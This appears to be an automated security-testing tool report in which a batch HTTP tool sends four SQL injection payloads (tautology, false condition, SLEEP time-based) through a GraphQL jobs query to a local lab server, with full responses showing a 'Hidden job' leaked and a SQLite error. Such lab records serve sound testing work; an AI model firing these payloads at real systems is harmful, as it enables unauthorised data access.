# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-1
- **Identifier**: graphql_sqli_packet_mode
- **Call ID**: 3ETjgVa8Au5QZi35koht8VFeJy8

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32841
concurrent: 4
delay-seconds: 0
https: auto
keyword: jobs
max-body-size: 8192
method: GET
packet: |
    GET {{PATH}} HTTP/1.1
    Host: 127.0.0.1:32841
    Accept: */*
paths: |-
    /graphql?query=%7Bjobs(jobType%3A%22normal%22)%7Bname%7D%7D
    /graphql?query=%7Bjobs(jobType%3A%22'%20OR%20'1'%3D'1%22)%7Bname%7D%7D
    /graphql?query=%7Bjobs(jobType%3A%22'%20AND%20'1'%3D'2%22)%7Bname%7D%7D
    /graphql?query=%7Bjobs(jobType%3A%22'%20OR%20SLEEP(3)--%20%22)%7Bname%7D%7D
redirect-times: 3
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [4/4] /graphql?query=%7Bjobs(jobType%3A%22'%20OR%20SLEEP(3)--%20%22)%7Bname%7D%7D -> Status: 200, Size: 125 bytes
[info] [3/4] /graphql?query=%7Bjobs(jobType%3A%22'%20AND%20'1'%3D'2%22)%7Bname%7D%7D -> Status: 200, Size: 22 bytes
[info] [1/4] /graphql?query=%7Bjobs(jobType%3A%22normal%22)%7Bname%7D%7D -> Status: 200, Size: 22 bytes
[info] [2/4] /graphql?query=%7Bjobs(jobType%3A%22'%20OR%20'1'%3D'1%22)%7Bname%7D%7D -> Status: 200, Size: 137 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Request #4: Found keyword 'jobs' in response
[info] Request #3: Found keyword 'jobs' in response
[info] Request #1: Found keyword 'jobs' in response
[info] Request #2: Found keyword 'jobs' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2569793326.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #4 ---
Path: /graphql?query=%7Bjobs(jobType%3A%22'%20OR%20SLEEP(3)--%20%22)%7Bname%7D%7D
Status: 200
Size: 125 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:39:24 GMT
server: uvicorn
content-type: application/json
Content-Length: 125

{"data": null, "errors": [{"message": "no such function: SLEEP", "locations": [{"line": 1, "column": 2}], "path": ["jobs"]}]}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 125
   6 | 
   7 > {"data": null, "errors": [{"message": "no such function: SLEEP", "locations": [{"line": 1, "column": 2}], "path": ["jobs"]}]}
                                                                                                                            ^~~~~   


--- Request #3 ---
Path: /graphql?query=%7Bjobs(jobType%3A%22'%20AND%20'1'%3D'2%22)%7Bname%7D%7D
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:39:24 GMT
server: uvicorn
content-type: application/json
Content-Length: 22

{"data": {"jobs": []}}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 22
   6 | 
   7 > {"data": {"jobs": []}}
                   ^~~~~     


--- Request #1 ---
Path: /graphql?query=%7Bjobs(jobType%3A%22normal%22)%7Bname%7D%7D
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:39:24 GMT
server: uvicorn
content-type: application/json
Content-Length: 22

{"data": {"jobs": []}}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 22
   6 | 
   7 > {"data": {"jobs": []}}
                   ^~~~~     


--- Request #2 ---
Path: /graphql?query=%7Bjobs(jobType%3A%22'%20OR%20'1'%3D'1%22)%7Bname%7D%7D
Status: 200
Size: 137 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:39:24 GMT
server: uvicorn
content-type: application/json
Content-Length: 137

{"data": {"jobs": [{"name": "Senior Frontend Dev"}, {"name": "Staff Backend Python"}, {"name": "Hidden job"}, {"name": "Frontend Dev"}]}}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 137
   6 | 
   7 > {"data": {"jobs": [{"name": "Senior Frontend Dev"}, {"name": "Staff Backend Python"}, {"name": "Hidden job"}, {"name": "Frontend Dev"}]}}
                   ^~~~~                                                                                                                        



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      /graphql?query=%7Bjobs(jobType%3A%22'%20OR%20...   200      125       
[info] 3      /graphql?query=%7Bjobs(jobType%3A%22'%20AND%2...   200      22        
[info] 1      /graphql?query=%7Bjobs(jobType%3A%22normal%22...   200      22        
[info] 2      /graphql?query=%7Bjobs(jobType%3A%22'%20OR%20...   200      137       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
